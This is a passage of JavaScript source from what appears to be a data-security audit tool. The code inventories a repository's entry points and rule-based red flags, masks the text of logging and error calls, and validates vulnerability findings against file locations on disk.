    add('resources/03-encryption-backups-audit.md');
  }
  if (stacks.includes('redis') || stacks.includes('mongodb') || stacks.includes('search_vector')) {
    add('resources/02-nosql-cache-vector-security.md');
    add('resources/03-encryption-backups-audit.md');
  }
  if (stacks.includes('migrations_orm')) {
    add('resources/stacks/migrations-orm-pools.md');
  }
  if (stacks.includes('warehouses_streaming')) {
    add('resources/stacks/warehouses-streaming-dlp.md');
  }
  if (stacks.includes('privacy_pii')) {
    add('resources/domains/privacy-by-code-pdp-gdpr.md');
  }
  return rec;
}

const DIAGNOSTIC_CALL_EXTS = new Set([
  '.ts',
  '.tsx',
  '.js',
  '.jsx',
  '.mjs',
  '.cjs',
  '.mts',
  '.cts',
  '.vue',
  '.svelte',
  '.astro',
  '.py',
  '.go',
  '.rs',
  '.java',
  '.kt',
  '.kts',
  '.swift',
  '.m',
  '.mm',
  '.dart',
  '.cs',
  '.php',
  '.c',
  '.cc',
  '.cpp',
  '.h',
  '.hpp',
]);

const DIAGNOSTIC_CALL_RE =
  /(?:\b(?:throw\s+new\s+(?:[A-Za-z_][A-Za-z0-9_$.\\]*\.)?[A-Za-z_][A-Za-z0-9_]*(?:Error|Exception)|raise\s+(?:[A-Za-z_][A-Za-z0-9_.]*\.)?[A-Za-z_][A-Za-z0-9_]*(?:Error|Exception)|new\s+(?:[A-Za-z_][A-Za-z0-9_$.\\]*\.)?[A-Za-z_][A-Za-z0-9_]*(?:Error|Exception)|(?:Error|Exception|TypeError|RangeError|SyntaxError|ReferenceError|URIError|EvalError|AggregateError|AssertionError|SecurityException|IllegalArgumentException|IllegalStateException|RuntimeException|InvalidOperationException|ArgumentException|ValueError|RuntimeError|PermissionError)|console\.(?:log|info|warn|error|debug|trace|assert)|Console\.Write(?:Line)?|(?:logger|log|logging)\.(?:log|info|warn|warning|error|debug|trace|fatal|critical|panic|print|println|printf|Print|Println|Printf|Fatal|Fatalf|Panic|Panicf)|slog\.(?:Info|Warn|Error|Debug)|fmt\.(?:Errorf|Print|Println|Printf)|errors\.(?:New|Errorf)|Log\.(?:v|d|i|w|e|wtf)|os_log|NSLog|debugPrint|error_log)|(?:\$?(?:logger|log)->|Log::)(?:log|info|warn|warning|error|debug|notice|critical|alert|emergency)|(?:\b(?:panic|eprintln|println|anyhow|bail)!))\s*\(/g;

const JS_REGEX_PREFIX_CHARS = new Set([
  '(', ',', '=', ':', '[', '!', '&', '|', '?', '{', '}', ';', '~', '^', '+', '-', '*', '%', '<', '>',
]);
const JS_REGEX_PREFIX_KEYWORDS = new Set([
  'return', 'case', 'throw', 'in', 'of', 'typeof', 'void', 'delete', 'await', 'yield', 'else', 'do', 'new',
]);

function canStartJsRegexLiteral(lineText, slashIdx, ext) {
  if (slashIdx + 1 >= lineText.length) return false;
  const next = lineText[slashIdx + 1];
  if (next === '/' || next === '*') return false;
  const isJsx = ext === '.jsx' || ext === '.tsx' || ext === '.vue' || ext === '.svelte' || ext === '.astro';
  let prev = slashIdx - 1;
  while (prev >= 0 && (lineText[prev] === ' ' || lineText[prev] === '\t')) prev--;
  if (prev < 0) return true;
  const prevCh = lineText[prev];
  if (isJsx && prevCh === '<' && prev === slashIdx - 1) return false;
  if (isJsx && next === '>' && prevCh === '}') return false;
  if (prevCh === '+' && prev > 0 && lineText[prev - 1] === '+') return false;
  if (prevCh === '-' && prev > 0 && lineText[prev - 1] === '-') return false;
  if (JS_REGEX_PREFIX_CHARS.has(prevCh)) return true;
  if (/[A-Za-z0-9_$]/.test(prevCh)) {
    let start = prev;
    while (start > 0 && prev - start < 12 && /[A-Za-z0-9_$]/.test(lineText[start - 1])) start--;
    const word = lineText.slice(start, prev + 1);
    if (!JS_REGEX_PREFIX_KEYWORDS.has(word)) return false;
    let beforeWord = start - 1;
    while (beforeWord >= 0 && (lineText[beforeWord] === ' ' || lineText[beforeWord] === '\t')) beforeWord--;
    if (beforeWord >= 0 && lineText[beforeWord] === '.') return false;
    return true;
  }
  return false;
}

function skipJsRegexLiteral(lineText, pos, ext, budgetRef) {
  if (budgetRef.remaining <= 0 || !canStartJsRegexLiteral(lineText, pos, ext)) return -1;
  let j = pos + 1;
  let inClass = false;
  while (j < lineText.length && budgetRef.remaining > 0) {
    budgetRef.remaining--;
    const c = lineText[j];
    if (c === '\\' && j + 1 < lineText.length) {
      j += 2;
      continue;
    }
    if (c === '[' && !inClass) {
      inClass = true;
      j++;
      continue;
    }
    if (c === ']' && inClass) {
      inClass = false;
      j++;
      continue;
    }
    if (c === '/' && !inClass) {
      j++;
      while (j < lineText.length && /[A-Za-z]/.test(lineText[j])) j++;
      return j;
    }
    j++;
  }
  return -1;
}

function maskDiagnosticLines(codeLines, ext = '.js') {
  if (!Array.isArray(codeLines) || codeLines.length === 0) return codeLines;
  if (ext === '.tf' || ext === '.hcl') {
    return codeLines.map((lineText) => {
      if (!lineText || lineText.length > MAX_LINE_LENGTH || !/\berror_message\s*=/.test(lineText)) return lineText;
      return lineText.replace(
        /(\berror_message\s*=\s*)"((?:[^"\\]|\\.)*)"/g,
        (_m, prefix, inner) => `${prefix}"${' '.repeat(inner.length)}"`
      );
    });
  }
  if (!DIAGNOSTIC_CALL_EXTS.has(ext)) return codeLines;

  const isJs =
    ext === '.ts' ||
    ext === '.tsx' ||
    ext === '.js' ||
    ext === '.jsx' ||
    ext === '.mjs' ||
    ext === '.cjs' ||
    ext === '.mts' ||
    ext === '.cts' ||
    ext === '.vue' ||
    ext === '.svelte' ||
    ext === '.astro';
  const isRust = ext === '.rs';
  const isGo = ext === '.go';
  const isPy = ext === '.py';
  const isAtString = ext === '.cs' || ext === '.m' || ext === '.mm';
  const MAX_DIAG_SPAN_LINES = 8;

  let diagDepth = 0;
  let spanRemaining = 0;
  let inBacktick = false;
  let interpDepth = 0;
  let interpQuote = null;
  let interpEsc = false;

  return codeLines.map((lineText) => {
    if (!lineText || lineText.length > MAX_LINE_LENGTH) {
      if (diagDepth > 0 && --spanRemaining <= 0) {
        diagDepth = 0;
        inBacktick = false;
        interpDepth = 0;
        interpQuote = null;
        interpEsc = false;
      }
      return lineText;
    }
    if (diagDepth === 0) {
      DIAGNOSTIC_CALL_RE.lastIndex = 0;
      if (!DIAGNOSTIC_CALL_RE.test(lineText)) return lineText;
    }

    const chars = lineText.split('');
    let i = 0;
    const regexBudget = { remaining: lineText.length };

    const scanDiagRange = (startIdx) => {
      let pos = startIdx;
      while (pos < lineText.length && diagDepth > 0) {
        const ch = lineText[pos];
        if (inBacktick) {
          if (interpDepth > 0) {
            if (interpQuote) {
              if (interpEsc) interpEsc = false;
              else if (ch === '\\') interpEsc = true;
              else if (ch === interpQuote) interpQuote = null;
              pos++;
              continue;
            }
            if (ch === "'" || ch === '"') {
              interpQuote = ch;
              pos++;
              continue;
            }
            if (isJs && ch === '/') {
              const rxEnd = skipJsRegexLiteral(lineText, pos, ext, regexBudget);
              if (rxEnd > pos) {
                pos = rxEnd;
                continue;
              }
            }
            if (ch === '{') interpDepth++;
            else if (ch === '}') {
              interpDepth--;
              if (interpDepth === 0) {
                interpQuote = null;
                interpEsc = false;
              }
            }
            pos++;
            continue;
          }
          if (ch === '\\' && pos + 1 < lineText.length) {
            if (diagDepth === 1) {
              chars[pos] = ' ';
              chars[pos + 1] = ' ';
            }
            pos += 2;
            continue;
          }
          if (ch === '$' && lineText[pos + 1] === '{') {
            interpDepth = 1;
            pos += 2;
            continue;
          }
          if (ch === '`') {
            inBacktick = false;
            pos++;
            continue;
          }
          if (diagDepth === 1) chars[pos] = ' ';
          pos++;
          continue;
        }
        if (isAtString && ch === '@' && lineText[pos + 1] === '"') {
          let j = pos + 2;
          while (j < lineText.length) {
            if (ext === '.cs' && lineText[j] === '"' && lineText[j + 1] === '"') {
              if (diagDepth === 1) {
                chars[j] = ' ';
                chars[j + 1] = ' ';
              }
              j += 2;
              continue;
            }
            if (ext !== '.cs' && lineText[j] === '\\' && j + 1 < lineText.length) {
              if (diagDepth === 1) {
                chars[j] = ' ';
                chars[j + 1] = ' ';
              }
              j += 2;
              continue;
            }
            if (lineText[j] === '"') break;
            if (diagDepth === 1) chars[j] = ' ';
            j++;
          }
          pos = j < lineText.length ? j + 1 : lineText.length;
          continue;
        }
        if (ch === '`' && isJs) {
          inBacktick = true;
          interpDepth = 0;
          pos++;
          continue;
        }
        if (ch === '`' && isGo) {
          let j = pos + 1;
          while (j < lineText.length && lineText[j] !== '`') {
            if (diagDepth === 1) chars[j] = ' ';
            j++;
          }
          pos = j < lineText.length ? j + 1 : lineText.length;
          continue;
        }
        if (isJs && ch === '/') {
          const rxEnd = skipJsRegexLiteral(lineText, pos, ext, regexBudget);
          if (rxEnd > pos) {
            pos = rxEnd;
            continue;
          }
        }
        if (ch === '"' || (ch === "'" && !isRust)) {
          const quote = ch;
          const isPyFString =
            isPy &&
            pos > 0 &&
            /(?:^|[^A-Za-z0-9_])(?:[rRuUbB]?[fF]|[fF][rR])$/.test(lineText.slice(Math.max(0, pos - 3), pos));
          let j = pos + 1;
          let pyBrace = 0;
          while (j < lineText.length) {
            const c = lineText[j];
            if (isPyFString) {
              if (pyBrace > 0) {
                if (c === '{') pyBrace++;
                else if (c === '}') pyBrace--;
                j++;
                continue;
              }
              if (c === '{') {
                if (lineText[j + 1] === '{') {
                  if (diagDepth === 1) {
                    chars[j] = ' ';
                    chars[j + 1] = ' ';
                  }
                  j += 2;
                  continue;
                }
                pyBrace = 1;
                j++;
                continue;
              }
            }
            if (c === '\\' && j + 1 < lineText.length) {
              if (diagDepth === 1) {
                chars[j] = ' ';
                chars[j + 1] = ' ';
              }
              j += 2;
              continue;
            }
            if (c === quote) break;
            if (diagDepth === 1) chars[j] = ' ';
            j++;
          }
          pos = j < lineText.length ? j + 1 : lineText.length;
          continue;
        }
        if (ch === '(') diagDepth++;
        else if (ch === ')') diagDepth--;
        pos++;
      }
      return pos;
    };

    let scanPos = 0;
    let preQuote = null;
    let preVerbatim = false;
    let preEsc = false;

    if (diagDepth > 0) {
      i = scanDiagRange(0);
      scanPos = i;
    }

    while (i < lineText.length) {
      DIAGNOSTIC_CALL_RE.lastIndex = i;
      const m = DIAGNOSTIC_CALL_RE.exec(lineText);
      if (!m) break;
      for (let k = scanPos; k < m.index; k++) {
        const c = lineText[k];
        if (preQuote) {
          if (preVerbatim) {
            if (c === '"' && lineText[k + 1] === '"') {
              k++;
            } else if (c === '"') {
              preQuote = null;
              preVerbatim = false;
            }
          } else if (preEsc) {
            preEsc = false;
          } else if (c === '\\' && !(isGo && preQuote === '`')) {
            preEsc = true;
          } else if (c === preQuote) {
            preQuote = null;
          }
        } else if (isJs && c === '/') {
          const rxEnd = skipJsRegexLiteral(lineText, k, ext, regexBudget);
          if (rxEnd > k) {
            k = rxEnd - 1;
          }
        } else if (ext === '.cs' && c === '@' && lineText[k + 1] === '"') {
          preQuote = '"';
          preVerbatim = true;
          k++;
        } else if (c === '"' || (c === "'" && !isRust) || (c === '`' && (isJs || isGo))) {
          preQuote = c;
          preVerbatim = false;
        }
      }
      scanPos = m.index;
      if (preQuote) {
        i = m.index + m[0].length;
        continue;
      }
      diagDepth = 1;
      spanRemaining = MAX_DIAG_SPAN_LINES;
      i = scanDiagRange(m.index + m[0].length);
      scanPos = i;
      preQuote = null;
      preVerbatim = false;
      preEsc = false;
    }

    if (diagDepth > 0 && --spanRemaining <= 0) {
      diagDepth = 0;
      inBacktick = false;
      interpDepth = 0;
      interpQuote = null;
      interpEsc = false;
    }

    return chars.join('');
  });
}

function maskDiagnosticMessageStrings(lineText, ext = '.js') {
  return maskDiagnosticLines([lineText], ext)[0];
}

function buildInventory(targetDir = '.', options = {}) {
  const maxEntries = Number.isInteger(options.maxEntries) && options.maxEntries >= 0 ? options.maxEntries : 200;
  const maxRedFlags = Number.isInteger(options.maxRedFlags) && options.maxRedFlags >= 0 ? options.maxRedFlags : 100;
  const maxFiles = Number.isInteger(options.maxFiles) && options.maxFiles >= 0 ? options.maxFiles : DEFAULT_MAX_FILES;
  const includeTests = Boolean(options.includeTests);
  const compact = Boolean(options.compact);
  const resolvedRoot = path.resolve(targetDir || '.');
  const coverageTracker = createCoverageTracker();
  const { files: allFiles, truncated: filesTruncated } = walkFiles(resolvedRoot, maxFiles, coverageTracker);
  const fileCache = new Map();
  const stackFiles = includeTests
    ? allFiles
    : allFiles.filter((f) => !isNonProdStackPath(toPosixPath(path.relative(resolvedRoot, f)), path.basename(f)));
  const nonProdStackFiles = includeTests
    ? []
    : allFiles.filter((f) => isNonProdStackPath(toPosixPath(path.relative(resolvedRoot, f)), path.basename(f)));
  const stacks = detectStacks(stackFiles, fileCache, resolvedRoot);
  const excludedStackSignals = collectExcludedStackSignals(nonProdStackFiles, stacks, fileCache, resolvedRoot);
  const entryPoints = [];
  const redFlags = [];
  let skippedTestFiles = 0;
  let skippedOverlongLines = 0;

  for (const filePath of allFiles) {
    const ext = path.extname(filePath).toLowerCase();
    const base = path.basename(filePath);
    const posixRel = toPosixPath(path.relative(resolvedRoot, filePath));
    const safeRel = sanitizeOutputPath(posixRel);
    const isTestFile = isTestOrFixturePath(posixRel, base);

    if (isBinaryCredentialFile(ext)) {
      if (!includeTests && isTestFile) {
        recordSkippedFile(coverageTracker, posixRel, 'test_or_fixture');
      } else {
        entryPoints.push({ file: safeRel, line: 1, categories: ['committed_credential_file'] });
        recordSkippedFile(coverageTracker, posixRel, 'binary_credential_file');
      }
      fileCache.delete(filePath);
      continue;
    }

    if (isDataManifest(base, posixRel) && (includeTests || !isTestFile)) {
      entryPoints.push({ file: safeRel, line: 1, categories: ['data_manifest_or_config'] });
    } else if (isSensitiveCredentialFile(ext, base) && (includeTests || !isTestFile)) {
      entryPoints.push({ file: safeRel, line: 1, categories: ['committed_credential_file'] });
    }

    const isCandidate = isRedFlagCandidateFile(ext, base);
    const scanCode = isCandidate && (includeTests || !isTestFile);
    let applicableRedFlags = [];
    if (isCandidate) {
      if (!includeTests && isTestFile) {
        skippedTestFiles++;
      } else {
        applicableRedFlags = RED_FLAG_RULES.filter((r) => r.matchFile(ext, base, posixRel));
      }
    }
    if (!includeTests && isTestFile && isCandidate) {
      recordSkippedFile(coverageTracker, posixRel, 'test_or_fixture');
    }

    if (!scanCode && applicableRedFlags.length === 0) {
      if (isSensitiveCredentialFile(ext, base) && (includeTests || !isTestFile)) {
        recordSkippedFile(coverageTracker, posixRel, 'unsupported_credential_file');
      } else if (isSensitiveCredentialFile(ext, base) && !includeTests && isTestFile && !isCandidate) {
        recordSkippedFile(coverageTracker, posixRel, 'test_or_fixture');
      }
      fileCache.delete(filePath);
      continue;
    }

    const content = getCachedText(filePath, fileCache);
    fileCache.delete(filePath);
    if (content === null) {
      recordSkippedFile(coverageTracker, posixRel, classifyUnreadable(filePath));
      continue;
    }
    if (!content) continue;
    coverageTracker.scannedFiles++;

    const rawLines = content.split(/\r?\n/);
    const lines = maskFileComments(rawLines, ext);
    const codeLines = maskDiagnosticLines(
      lines.map((lineText) => {
        if (lineText.length > MAX_LINE_LENGTH) return '';
        return isCommentLine(lineText, ext, base) ? '' : stripInlineComment(lineText, ext, base);
      }),
      ext
    );
    const fileCtx = {
      ext,
      base,
      isEnv: isEnvFile(base),
      isClickhouseUsers: CLICKHOUSE_USERS_RE.test(base) && /<(?:clickhouse|yandex)>/i.test(content),
      secDefinerCache: new Map(),
      rlsPolicyCache: new Map(),
      ormContextCache: new Map(),
      pgGrantCheckedSpans: new Map(),
      logUnclosedSafeLines: new Set(),
    };

    lines.forEach((lineText, idx) => {
      if (lineText.length > MAX_LINE_LENGTH) {
        skippedOverlongLines++;
        return;
      }
      const codeLine = codeLines[idx];

      if (scanCode && codeLine.trim()) {
        const matched = [];
        for (const pat of ENTRY_POINT_PATTERNS) {
          if (pat.regex.test(codeLine)) matched.push(pat.type);
        }
        if (matched.length > 0) {
          entryPoints.push({ file: safeRel, line: idx + 1, categories: matched });
        }
      }

      if (applicableRedFlags.length > 0 && codeLine.trim()) {
        for (const rf of applicableRedFlags) {
          const lineRe = rf._globalRegex;
          lineRe.lastIndex = 0;
          let matchedRule = false;
          let match;
          while ((match = lineRe.exec(codeLine)) !== null) {
            if (!rf.customCheck || rf.customCheck(codeLines, idx, match, fileCtx)) {
              matchedRule = true;
              break;
            }
            if (rf.lineScopedCheck) break;
            if (match[0].length === 0) lineRe.lastIndex++;
          }
          if (!matchedRule) continue;
          redFlags.push({
            id: rf.id,
            rule: rf.rule,
            signal: rf.signal,
            requires_falsification: true,
            file: safeRel,
            line: idx + 1,
            message: rf.message,
          });
        }
      }
    });
  }

  const summaryByCategory = {};
  for (const ep of entryPoints) {
    for (const cat of ep.categories) {
      summaryByCategory[cat] = (summaryByCategory[cat] || 0) + 1;
    }
  }
  const redFlagsByRule = {};
  for (const rf of redFlags) {
    redFlagsByRule[rf.rule] = (redFlagsByRule[rf.rule] || 0) + 1;
  }

  const recommendedResources = computeRecommendedResources(stacks);
  const addRec = (p) => {
    if (!recommendedResources.includes(p)) recommendedResources.push(p);
  };
  if (redFlagsByRule['DAT-07'] || redFlagsByRule['DAT-10']) {
    addRec('resources/03-encryption-backups-audit.md');
  }
  if (redFlags.length > 0 && recommendedResources.length === 0) {
    if (redFlagsByRule['DAT-05'] || redFlagsByRule['DAT-06']) {
      addRec('resources/02-nosql-cache-vector-security.md');
    } else {
      addRec('resources/01-postgresql-mysql-hardening.md');
    }
    addRec('resources/03-encryption-backups-audit.md');
  }

  const compacted = compact ? compactEntryPoints(entryPoints, maxEntries) : null;
  const truncated = compact ? compacted.truncated : maxEntries > 0 && entryPoints.length > maxEntries;
  const returned = compact
    ? compacted.returned
    : truncated
      ? selectPrioritizedEntries(entryPoints, maxEntries)
      : entryPoints;
  const returnedEntryCount = compact ? compacted.returnedEntryCount : returned.length;
  const redFlagsTruncated = maxRedFlags > 0 && redFlags.length > maxRedFlags;
  const returnedRedFlags = redFlagsTruncated ? selectPrioritizedRedFlags(redFlags, maxRedFlags) : redFlags;

  return {
    platform: 'data',
    paths_are_untrusted_data: true,
    target: sanitizeOutputPath(resolvedRoot),
    detected_stacks: stacks,
    recommended_resources: recommendedResources,
    total_files_walked: allFiles.length,
    total_files_scanned: coverageTracker.scannedFiles,
    coverage: buildCoverageReport(coverageTracker, allFiles, {
      filesTruncated,
      skippedOverlongLines,
      rootDir: resolvedRoot,
      excludedStackSignals,
    }),
    files_truncated: filesTruncated,
    max_files_limit: maxFiles,
    skipped_overlong_lines: skippedOverlongLines,
    total_entry_points: entryPoints.length,
    returned_entry_points: returnedEntryCount,
    ...(compact
      ? {
          compact: true,
          total_entry_files: compacted.groupedTotal,
          returned_entry_files: returned.length,
        }
      : {}),
    truncated,
    summary_by_category: summaryByCategory,
    entry_points: returned,
    red_flags_note: RED_FLAGS_NOTE,
    red_flags_include_tests: includeTests,
    red_flags_skipped_test_files: skippedTestFiles,
    total_red_flags: redFlags.length,
    returned_red_flags: returnedRedFlags.length,
    red_flags_truncated: redFlagsTruncated,
    red_flags_by_rule: redFlagsByRule,
    red_flags: returnedRedFlags,
  };
}

function scanRedFlags(targetDir = '.', options = {}) {
  const inv = buildInventory(targetDir, {
    maxEntries: 0,
    maxRedFlags: options.maxRedFlags ?? 100,
    maxFiles: options.maxFiles,
    includeTests: Boolean(options.includeTests),
  });
  return {
    platform: 'data',
    paths_are_untrusted_data: true,
    target: inv.target,
    detected_stacks: inv.detected_stacks,
    total_files_walked: inv.total_files_walked,
    total_files_scanned: inv.total_files_scanned,
    coverage: inv.coverage,
    files_truncated: inv.files_truncated,
    skipped_overlong_lines: inv.skipped_overlong_lines,
    red_flags_note: inv.red_flags_note,
    include_tests: inv.red_flags_include_tests,
    skipped_test_files: inv.red_flags_skipped_test_files,
    total_red_flags: inv.total_red_flags,
    returned_red_flags: inv.returned_red_flags,
    truncated: inv.red_flags_truncated,
    red_flags_by_rule: inv.red_flags_by_rule,
    red_flags: inv.red_flags,
  };
}

function isValidDataRule(rule) {
  if (typeof rule !== 'string') return false;
  const match = /^DAT-(\d{2})$/.exec(rule);
  if (!match) return false;
  const num = Number(match[1]);
  return num >= 1 && num <= 16;
}

function isPathWithin(basePath, candidatePath) {
  const normBase = process.platform === 'win32' || process.platform === 'darwin' ? basePath.toLowerCase() : basePath;
  const normCand = process.platform === 'win32' || process.platform === 'darwin' ? candidatePath.toLowerCase() : candidatePath;
  const prefix = normBase.endsWith(path.sep) ? normBase : normBase + path.sep;
  return normCand === normBase || normCand.startsWith(prefix);
}

function verifyLocationOnDisk(rootDir, location, fileLinesCache, options = {}) {
  const trimmed = location.trim();
  const match = /^(.+?):(\d+)(?::(\d+))?$/.exec(trimmed);
  if (!match) {
    const sep = trimmed.lastIndexOf(':');
    if (sep <= 0) return `location "${location}" must be in "file:line" format when --root is set.`;
    return `location "${location}" has invalid line number "${trimmed.slice(sep + 1).trim()}".`;
  }
  const relFile = match[1].trim();
  const lineNum = Number(match[2]);
  const colNum = match[3] !== undefined ? Number(match[3]) : null;
  if (!relFile) return `location "${location}" must be in "file:line" format when --root is set.`;
  if (!Number.isInteger(lineNum) || lineNum < 1 || (colNum !== null && (!Number.isInteger(colNum) || colNum < 1))) {
    return `location "${location}" has invalid line number "${match[2]}".`;
  }
  let realRoot;
  try {
    realRoot = fs.realpathSync(path.resolve(rootDir));
  } catch {
    return `invalid --root directory "${rootDir}".`;
  }
  const fullPath = path.resolve(realRoot, relFile);
  if (!isPathWithin(realRoot, fullPath)) {
    return `location "${location}" escapes --root directory.`;
  }
  let realTarget;
  try {
    realTarget = fs.realpathSync(fullPath);
  } catch {
    return `location "${location}" references a file that does not exist under --root.`;
  }
  if (!isPathWithin(realRoot, realTarget)) {
    return `location "${location}" resolves via symlink outside --root directory.`;
  }
  try {
    if (!fs.statSync(realTarget).isFile()) {
      return `location "${location}" references a file that does not exist under --root.`;
    }
  } catch {
    return `location "${location}" references a file that does not exist under --root.`;
  }
  const ext = path.extname(realTarget).toLowerCase();
  const base = path.basename(realTarget);
  let cached = fileLinesCache.get(realTarget);
  if (cached === undefined) {
    const content = safeReadText(realTarget);
    if (content === null) return `location "${location}" could not be read under --root.`;
    const rawLines = content.split(/\r?\n/);
    const needsMasking = C_STYLE_COMMENT_EXTS.has(ext) || ext === '.sql' || ext === '.xml' || ext === '.py';
    const maskedLines = needsMasking ? maskFileComments(rawLines, ext) : null;
    cached = { rawLines, maskedLines };
    fileLinesCache.set(realTarget, cached);
  }
  if (lineNum > cached.rawLines.length) {
    return `location "${location}" line ${lineNum} exceeds file length (${cached.rawLines.length} lines).`;
  }
  const rawLine = cached.rawLines[lineNum - 1];
  if (!rawLine.trim()) {
    return `location "${location}" points at a blank line; cite the line that contains the vulnerable code or config.`;
  }
  if (
    options.rejectCommentLine &&
    (isCommentLine(rawLine, ext, base) || (cached.maskedLines !== null && !cached.maskedLines[lineNum - 1].trim()))
  ) {
    return `location "${location}" points at a comment-only line; EXPLOITABLE findings must cite executable code or config.`;
  }
  if (options.codeSnippet !== undefined && options.codeSnippet !== null) {
    if (typeof options.codeSnippet !== 'string' || options.codeSnippet.replace(/\s+/g, '').length < MIN_CODE_SNIPPET_CHARS) {
      return `code_snippet must be a string with at least ${MIN_CODE_SNIPPET_CHARS} non-whitespace characters.`;
    }
    const snippetTrimmed = options.codeSnippet.trim();
    const snippetLineCount = Math.max(1, snippetTrimmed.split(/\r?\n/).length);
    const startIdx = lineNum - 1;
    const endIdx = Math.min(cached.rawLines.length - 1, lineNum - 1 + snippetLineCount - 1);
    const rawSlice = cached.rawLines.slice(startIdx, endIdx + 1);
    const sourceSlice =
      options.rejectCommentLine && cached.maskedLines !== null
        ? cached.maskedLines.slice(startIdx, endIdx + 1)
        : rawSlice;
    const comparableSlice = options.rejectCommentLine
      ? sourceSlice.map((l) => (isCommentLine(l, ext, base) ? '' : stripInlineComment(l, ext, base)))
      : sourceSlice;
    const windowNorm = comparableSlice.join('\n').trim().replace(/\s+/g, ' ');
    const snippetNorm = snippetTrimmed.replace(/\s+/g, ' ');
    let matchedSnippet = windowNorm.includes(snippetNorm);
    if (!matchedSnippet && options.rejectCommentLine) {
      const rawWindowNorm = rawSlice.join('\n').trim().replace(/\s+/g, ' ');
      if (rawWindowNorm.includes(snippetNorm)) {
        const snippetLines = snippetTrimmed.split(/\r?\n/);
        const snippetMasked =
          C_STYLE_COMMENT_EXTS.has(ext) || ext === '.sql' || ext === '.xml' || ext === '.py'
            ? maskFileComments(snippetLines, ext)
            : snippetLines;
        const snippetCodeOnly = snippetMasked
          .map((l) => (isCommentLine(l, ext, base) ? '' : stripInlineComment(l, ext, base)))
          .join('\n')
          .trim();
        const snippetCodeNorm = snippetCodeOnly.replace(/\s+/g, ' ');
        if (snippetCodeOnly.replace(/\s+/g, '').length >= MIN_CODE_SNIPPET_CHARS && windowNorm.includes(snippetCodeNorm)) {
          matchedSnippet = true;
        }
      }
    }
    if (!matchedSnippet) {
      return `code_snippet does not match actual code around "${location}" on disk.`;
    }
  }
  return null;
}

const TRACE_LINKS = ['entry_point', 'data_flow', 'failed_control', 'impact'];
const MIN_TRACE_LINK_CHARS = 8;
const MIN_CODE_SNIPPET_CHARS = 4;

function checkTraceQuality(trace) {
  if (!TRACE_LINKS.every((key) => isNonEmptyString(trace[key]))) return [];
  const problems = [];
  const tooShort = TRACE_LINKS.filter((key) => trace[key].trim().length < MIN_TRACE_LINK_CHARS);
  if (tooShort.length > 0) {
    problems.push(
      `exploit_trace links too short (< ${MIN_TRACE_LINK_CHARS} chars): ${tooShort.join(', ')}. Describe the concrete route, sink, missing control, and impact.`
    );
  }
  const lowEntropy = TRACE_LINKS.filter((key) => {
    const val = trace[key].trim();
    const compact = val.replace(/\s+/g, '').toLowerCase();
    return val.length >= MIN_TRACE_LINK_CHARS && (new Set(compact).size < 4 || !/[a-z0-9]{2,}/i.test(val));
  });
  if (lowEntropy.length > 0) {
    problems.push(
      `exploit_trace links lack meaningful detail (placeholder/repeated chars): ${lowEntropy.join(', ')}.`
    );
  }
  const normalized = TRACE_LINKS.map((key) => trace[key].trim().toLowerCase().replace(/\s+/g, ' '));
  if (new Set(normalized).size < TRACE_LINKS.length) {
    problems.push('exploit_trace links must be distinct (repeated text carries no evidence).');
  }
  return problems;
}

function validateFindings(payload, options = {}) {
  const errors = [];
  const rootDir = options.rootDir ? path.resolve(options.rootDir) : null;
  const fileLinesCache = new Map();
  if (!payload || typeof payload !== 'object' || !Array.isArray(payload.findings)) {
    return { valid: false, errors: ['Root JSON must be an object containing a "findings" array.'] };
  }

  const allowedStatuses = new Set(['EXPLOITABLE', 'UNVERIFIED', 'HARDENING']);
  const exploitableSeverities = new Set(['CRITICAL', 'HIGH', 'MEDIUM']);
  const nonExploitableSeverities = new Set(['LOW', 'INFO', null, undefined]);
  const seenIds = new Set();
  if (options.requireRoot && !rootDir) {
    errors.push(
      '--root <dir> is required so file:line locations are verified on disk (or pass --allow-unverified-locations to skip disk checks).'
    );
  }
  let rootValid = false;
  if (rootDir) {
    try {
      if (fs.statSync(rootDir).isDirectory()) {
        fs.realpathSync(rootDir);
        rootValid = true;
      } else {
        errors.push(`invalid --root directory "${options.rootDir}" (not a directory).`);
      }
    } catch {
      errors.push(`invalid --root directory "${options.rootDir}".`);
    }
  }

  let snippetsVerified = 0;
  const missingSnippetExploitableIds = [];

  payload.findings.forEach((item, index) => {
    const prefix = `findings[${index}] (${item && isNonEmptyString(item.id) ? item.id : 'no-id'})`;
    if (!item || typeof item !== 'object') {
      errors.push(`${prefix}: finding must be an object.`);
      return;
    }
    if (!isNonEmptyString(item.id)) {
      errors.push(`${prefix}: missing non-empty "id".`);
    } else if (seenIds.has(item.id)) {
      errors.push(`${prefix}: duplicate finding "id" "${item.id}".`);
    } else {
      seenIds.add(item.id);
    }
    if (!isValidDataRule(item.rule)) {
      errors.push(`${prefix}: missing or invalid "rule" (expected DAT-01..16).`);
    }
    const hasSnippetField = item.code_snippet !== undefined;
    let snippetFormatValid = true;
    if (hasSnippetField) {
      if (typeof item.code_snippet !== 'string' || item.code_snippet.replace(/\s+/g, '').length < MIN_CODE_SNIPPET_CHARS) {
        errors.push(`${prefix}: "code_snippet" must be a string with at least ${MIN_CODE_SNIPPET_CHARS} non-whitespace characters.`);
        snippetFormatValid = false;
      }
    }
    if (!isNonEmptyString(item.location)) {
      errors.push(`${prefix}: missing "location" (expected "file:line").`);
    } else if (rootDir && rootValid) {
      const locErr = verifyLocationOnDisk(rootDir, item.location, fileLinesCache, {
        rejectCommentLine: item.status === 'EXPLOITABLE',
        codeSnippet: hasSnippetField && snippetFormatValid ? item.code_snippet : undefined,
      });
      if (locErr) errors.push(`${prefix}: ${locErr}`);
      else if (hasSnippetField && snippetFormatValid) snippetsVerified++;
    }
    if (!allowedStatuses.has(item.status)) {
      errors.push(`${prefix}: invalid "status" "${item.status}" (must be EXPLOITABLE, UNVERIFIED, or HARDENING).`);
      return;
    }
    if (item.status === 'EXPLOITABLE') {
      if (!exploitableSeverities.has(item.severity)) {
        errors.push(`${prefix}: EXPLOITABLE finding must have severity CRITICAL, HIGH, or MEDIUM.`);
      }
      const trace = item.exploit_trace;
      if (
        !trace ||
        typeof trace !== 'object' ||
        !isNonEmptyString(trace.entry_point) ||
        !isNonEmptyString(trace.data_flow) ||
        !isNonEmptyString(trace.failed_control) ||
        !isNonEmptyString(trace.impact)
      ) {
        errors.push(
          `${prefix}: EXPLOITABLE finding requires non-empty 4-link "exploit_trace" strings (entry_point, data_flow, failed_control, impact).`
        );
      }
      if (trace && typeof trace === 'object') {
        for (const problem of checkTraceQuality(trace)) errors.push(`${prefix}: ${problem}`);
      }
      if (item.falsification_checked !== true) {
